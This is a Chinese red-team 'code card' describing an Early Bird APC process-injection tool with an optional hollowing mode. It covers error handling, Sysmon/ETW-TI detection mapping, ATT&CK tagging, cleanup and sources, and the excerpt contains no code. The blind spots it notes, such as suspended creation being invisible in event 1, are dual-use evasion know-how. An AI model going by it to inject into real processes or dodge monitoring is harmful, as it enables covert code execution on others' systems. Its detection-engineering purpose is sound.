| `QueueUserAPC` 或 `NtQueueApcThread` 失败（含线程正在终止返回 `ERROR_GEN_FAILURE`(31)） | 子进程仍挂起，`ChildGuard` 调 `TerminateProcess` 确保无残留；不调用 `ResumeThread` | 4 或 2 | `E_PERM`/`E_INTERNAL`（`apc.fail`） |
| `ResumeThread` 返回 `(DWORD)-1` | 子进程仍挂起，`ChildGuard` 终止子进程 | 4 或 2 | `E_PERM`/`E_INTERNAL`（`thread.resume_fail`） |
| `ResumeThread` 返回值不是 1（0 或 >1） | 记 `WARN`（可能被外部挂起），继续等待；超时后仍终止子进程 | 0 或 2 | `WARN`（`thread.resumed`） |
| `WaitForSingleObject` 返回 `WAIT_TIMEOUT` 或 `WAIT_FAILED` | 主动 `TerminateProcess` 结束自建子进程并等待 2 秒确认，然后关闭句柄退出 | 2 | `E_TIMEOUT`/`E_INTERNAL`（`child.wait`、`child.terminated`） |
| 子进程在非零退出码下结束（常见于 `--mode unmap` 解映射后入口点异常） | `child.exited` 记 `WARN` 与退出码；注入链已成功，返回 0；子进程已终止无需额外清理 | 0 | `E_OK`（`WARN`） |
| `--selftest` | 只完成配置合并、PE 头与桩长度检查及 JSON 日志行自检；不创建子进程、不调用 NT API | 0 | `selftest.begin`/`selftest.log`/`selftest.ok` |
| 未捕获 C++ 异常 | `catch` 记 `fatal`，`ChildGuard` 析构终止可能仍在挂起的子进程并关句柄 | 2 | `E_INTERNAL`（`fatal`） |

## 对应检测观测

以下观测点按 Microsoft 官方文档与库内检测资料整理；本卡只做静态撰写与文档核对，未在真实 Sysmon、EDR 或隔离靶场采集事件，字段命中条件与阈值需在隔离靶场按 D15/D16 核对后回填。库内衔接材料：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)（含 Early Bird / 线程劫持对照行）、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)（第 4 节 EarlyBird 与 `T1055.004.yaml`、第 3 节 `T1055.012`）、[Sigma 规则 README](../../../Sigma规则/README.md)、[Windows 审计证据 README](../../../Windows审计证据/README.md)、[EDR 对抗与终端监控 README](../../../EDR对抗与终端监控/README.md)。

- **Sysmon 事件 ID 1（ProcessCreate）**：字段含 `ProcessId`、`ParentProcessId`、`Image`、`ParentImage`、`CommandLine`、`CurrentDirectory`、`Hashes`、`User` 等；本卡创建 `<PAYLOAD_PATH>` 时产生，`ParentImage` 为本卡程序、`CommandLine` 含被创建的自备测试程序路径。**事件 1 看不出 `CREATE_SUSPENDED` 标志**，只能与后续内存/APC 遥测做时间关联；库内 `进程注入家族：检测映射` 也指出 4688 对挂起创建不可见。
- **Windows 安全日志 4688（Process Creation）**：字段含 `Creator Process ID`、`New Process ID`、`New Process Name`、`Process Command Line`、`Token Elevation Type`；与 Sysmon 1 同样只证明父-子创建关系，需启用「Include command line in process creation events」才有命令行。单凭 4688 无法区分本卡与正常进程启动。
- **Sysmon 事件 ID 8（CreateRemoteThread）与 10（ProcessAccess）**：交接清单行列出 Sysmon 1/8/25，需按实际调用链写清边界。本卡使用 APC 排队，**不调用 `CreateRemoteThread`，事件 8 通常不产生**（仅当变体改用远程线程执行时才出现，字段 `StartAddress`、`StartModule`、`StartFunction` 中后两者为推断值）；本卡也不调用 `OpenProcess`，进程与线程句柄直接来自 `CreateProcessW`，因此**事件 10 通常不产生**。若改为打开既有进程或引入外部扫描器，事件 10 的 `GrantedAccess` 才会出现 `PROCESS_VM_WRITE`(0x20)/`PROCESS_VM_OPERATION`(0x8)/`PROCESS_QUERY_INFORMATION`(0x400) 等组合。
- **Sysmon 事件 ID 25（ProcessTampering）**：检测映像替换，典型判读字符串为 `Image is replaced` / `File is locked` / `Image is locked`（见库内 `进程注入家族：检测映射` 第 31 行）。`--mode alloc` 不解除原映像，通常不触发；`--mode unmap` 调用 `NtUnmapViewOfSection` 后在原基址重新分配私有页，可能命中事件 25。事件 25 是否在该分支稳定触发取决于 Sysmon 版本与配置，需靶场回填。
- **映像基址与磁盘文件不一致**：`--mode unmap` 下，PEB `ImageBaseAddress` 仍指向原基址，但 `VirtualQueryEx` 显示该处为 `MEM_PRIVATE`（先 `PAGE_READWRITE`、后 `PAGE_EXECUTE_READ`）而非 `MEM_IMAGE`，主模块不在 PEB 加载器模块列表中，与磁盘 `<PAYLOAD_PATH>` 的节内容不一致；这与 Process Hollowing 判读一致。`--mode alloc` 下基址处仍是原映像且**与磁盘文件一致**，桩位于另一处 `MEM_PRIVATE` 可执行页，不能用「基址不一致」判定，应改查「无映像可执行页」与主线程 APC/调用链。两种分支都不产生以桩为 `ImageLoaded` 的 Sysmon 7 事件（桩不经加载器映射为映像）。
- **进程创建后立即远程写入**：本卡在 `CreateProcessW` 后极短时间窗内完成 `NtReadVirtualMemory`、`VirtualAllocEx`/`NtUnmapViewOfSection`、`WriteProcessMemory`、`VirtualProtectEx`、`NtQueueApcThread`/`QueueUserAPC`、`ResumeThread`。Sysmon 标准事件**没有单独的跨进程内存写入事件**；该链条主要依赖 ETW-TI（`Microsoft-Windows-Threat-Intelligence`）的 `NtAllocateVirtualMemory`、`NtWriteVirtualMemory`、`NtProtectVirtualMemory`、`NtUnmapViewOfSection`、`NtQueueApcThread`、`NtResumeThread` 等内核可见遥测，或具备用户态 API 钩子/内核回调的 EDR。ETW-TI 需要专用消费者与相应许可，普通 ETW 会话默认收不到；具体 provider/guid 与规则编号：**写卡时回填**（靶场按 D15/D16 采集后核对）。
- **主线程 APC 排队与入口点前执行**：`QueueUserAPC` 不单独产生 Sysmon 事件；具备 ETW-TI 或 EDR 钩子的环境可关联 `NtQueueApcThread`（目标为主线程 TID）在 `NtResumeThread` 之前出现，且 APC 例程地址落在刚写入的私有可执行页内。单纯从子进程主线程调用栈看，APC 分发栈位于 ntdll 初始化阶段、尚未出现 `<PAYLOAD_PATH>` 的入口帧；该判读依赖采集时刻与符号，尚未在本卡核对具体栈帧字段：**写卡时回填**。
- **本程序自产日志与进程创建**：工具自身启动若有 Sysmon 1/4688，`CommandLine` 含 `--payload`、`--shellcode`、`--mode`、`--apc`、`--wait-ms` 等参数；`stderr` 日志的 `process.created`、`imagebase.ok`、`alloc.ok`、`write.ok`、`protect.ok`、`apc.queued`、`thread.resumed`、`child.exited` 可与主机遥测按 PID/TID 与时间顺序对照（日志在 `stderr`，不进入子进程）。
- **ATT&CK 回填**：主链归入 `T1055.004`（Asynchronous Procedure Call，APC 注入），库内 [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 第 4 节将 EarlyBird 示例归于 `T1055.004`；`--mode unmap` 分支因解除原映像、写入后基址与磁盘不一致，可对照 `T1055.012`（Process Hollowing，同文第 3 节）；基类 `T1055`（Process Injection）。**不勾选 `T1055.003`**：该子技术是挂起并改写既有线程上下文（线程执行劫持），本卡未调用 `SetThreadContext` 改写 `RIP`，仅依赖 APC 队列与 `NtTestAlert` 时序。库内 D15/D16 对应映射条目与 Sigma 规则名：**写卡时回填**。

## 清理与回滚

- 子进程残留处理：程序在 `CreateProcessW` 成功后即建立 `ChildGuard`，任何失败、超时或 C++ 异常退出前都对未确认正常退出的自建子进程调用 `TerminateProcess(hProcess, 1)` 并等待 2 秒确认；`--selftest` 与参数/配置/文件校验失败根本不创建子进程。若本卡工具被调试器或任务管理器强行终止，已在挂起状态的子进程不会自动退出，应按 `Get-Process` 核对本卡创建的 PID 后用 `Stop-Process -Id <子进程PID> -Force` 或 `taskkill /PID <子进程PID> /F` **只结束该自建 PID**，不按映像名批量结束系统进程；结束后其地址空间（含私有可执行页与未投递 APC）由系统回收。
- 不可原地回滚的分支：`--mode unmap` 已调用 `NtUnmapViewOfSection` 后无法恢复原映像映射，也不应对仍在运行或挂起的线程调用 `VirtualFreeEx`；本卡选择终止自建子进程，不尝试「还原原映像」。如需重测，重新运行 `--mode alloc` 或重启隔离虚拟机并恢复测试前快照。
- 删除测试文件与日志：删除隔离机上的自备 `<PAYLOAD_PATH>` 测试程序、`<SHELLCODE_FILE>` 桩文件、`EarlyBird注入.exe` 与 `.obj`、临时 `cskf.json`、重定向的 `stderr` 日志文件与临时测试脚本；确认工作目录与仓库中只保留本卡 Markdown，没有二进制、日志与测试脚本。
- 清理环境变量与配置：本卡涉及的 `CSKF_PAYLOAD_PE`、`CSKF_PAYLOAD_PATH`、`CSKF_SHELLCODE_FILE`、`CSKF_LOG_LEVEL`、`CSKF_CONFIG` 只在隔离靶场当前 shell 临时设置，用 `Remove-Item Env:CSKF_*`（PowerShell）或 `unset CSKF_PAYLOAD_PE CSKF_PAYLOAD_PATH CSKF_SHELLCODE_FILE CSKF_LOG_LEVEL CSKF_CONFIG`（Bash）清除，并在新开 shell 中用 `Get-ChildItem Env:CSKF_*` 确认不存在。
- 恢复观测与快照：若为采集事件临时调整过 Sysmon 配置或开启过 WER LocalDumps，用备份配置重新加载（`sysmon -c <备份配置>`）或恢复快照，删除采集到的 evtx 副本与转储文件；恢复后核对任务管理器/`Get-Process` 无本卡工具与挂起子进程、测试目录不存在、环境变量为空、Sysmon 配置与测试前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-18 需求行（调用链、前提与占位符、检测观测要求）。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-18 行（本次按限制只写卡文件，未改 README 与交接表）。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)：Early Bird/线程劫持对照行、Sysmon 事件号与盲区。
- [Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)：Sysmon 字段、EarlyBird 与 T1055.004/012/003 对照、规则方向。

### 官方文档与标准（取得日期 2026-12-22）

| 标题 | 发布者 | 原始地址 | 版本 | 取得日期 | 许可 |
| --- | --- | --- | --- | --- | --- |
| QueueUserAPC function (processthreadsapi.h) | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-queueuserapc> | 在线文档（Windows XP+，核对 2026-12-22） | 2026-12-22 | 项目补写，MIT（原页版权归发布方） |
| CreateProcessW function (processthreadsapi.h) | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessw> | 在线文档（Windows XP+，核对 2026-12-22） | 2026-12-22 | 项目补写，MIT（原页版权归发布方） |
| Process Creation Flags (WinBase.h) | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/procthread/process-creation-flags> | 在线文档（`CREATE_SUSPENDED`=0x4、`CREATE_UNICODE_ENVIRONMENT`=0x400，核对 2026-12-22） | 2026-12-22 | 项目补写，MIT（原页版权归发布方） |
| ResumeThread function (processthreadsapi.h) | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-resumethread> | 在线文档（核对 2026-12-22） | 2026-12-22 | 项目补写，MIT（原页版权归发布方） |
| Sysmon events / Sysmon 下载页 | Microsoft / Sysinternals | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> ；<https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | Sysmon v15.31（2026-12-15，见库内已核对记录）；事件 1/8/10/25 | 2026-12-22 | 项目补写，MIT（原页版权归发布方） |
| Windows SDK Downloads / Archive | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads-archive> | 基线 10.0.22621（D02 第 8 节） | 2026-12-22 | 项目补写，MIT（原页版权归发布方） |
| MITRE ATT&CK：T1055 / T1055.004 / T1055.012 / T1055.003 | The MITRE Corporation | <https://attack.mitre.org/techniques/T1055/> ；<https://attack.mitre.org/techniques/T1055/004/> ；<https://attack.mitre.org/techniques/T1055/012/> ；<https://attack.mitre.org/techniques/T1055/003/> | 在线条目（核对 2026-12-22） | 2026-12-22 | 项目补写，MIT（原站条款归发布方） |
| NtQueueApcThread（原生 API 原型与 3 参数约定） | NtDoc（社区文档） | <http://ntdocs.eeacks.cc/ntqueueapcthread> | 在线页面（2026-12-22 查阅；Microsoft Learn 未提供该函数的公开文档页） | 2026-12-22 | 项目补写，MIT（原站许可未核实） |

未能在官方文档中取得稳定结论的事项：`PROCESS_BASIC_INFORMATION` 与 PEB 的 x64 偏移以 Windows 10/11 x64 通行结构为准，需在目标版本用 WinDbg `dt`/`!peb` 核对；`NtQueueApcThread`、`NtUnmapViewOfSection`、`NtQueryInformationProcess`、`NtReadVirtualMemory` 的具体 `NTSTATUS` 取值与 Sysmon 25、`NtQueueApcThread` 遥测字段未在隔离靶场实测，按「写卡时回填」处理；`<PAYLOAD_PATH>` 按交接清单行命名并映射到 D02 第 2.4 节的 `<PAYLOAD_PE>`，尚未在 D02 第 2 节与 D18 术语表登记，需维护者同步。

### 许可

本文与所附源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、事件编号、API 名称、URL、WinDbg 命令、MITRE ATT&CK 编号与社区文档地址归各自发布方所有，仅作出处标注与事实核对；第三方文档的完整内容与使用条款以对应 URL 为准。文中不包含真实 C2 地址、令牌、凭据、主机名、用户名与真实恶意 shellcode，示例桩仅为 3 字节无害返回指令。

取得日期：2026-12-22。
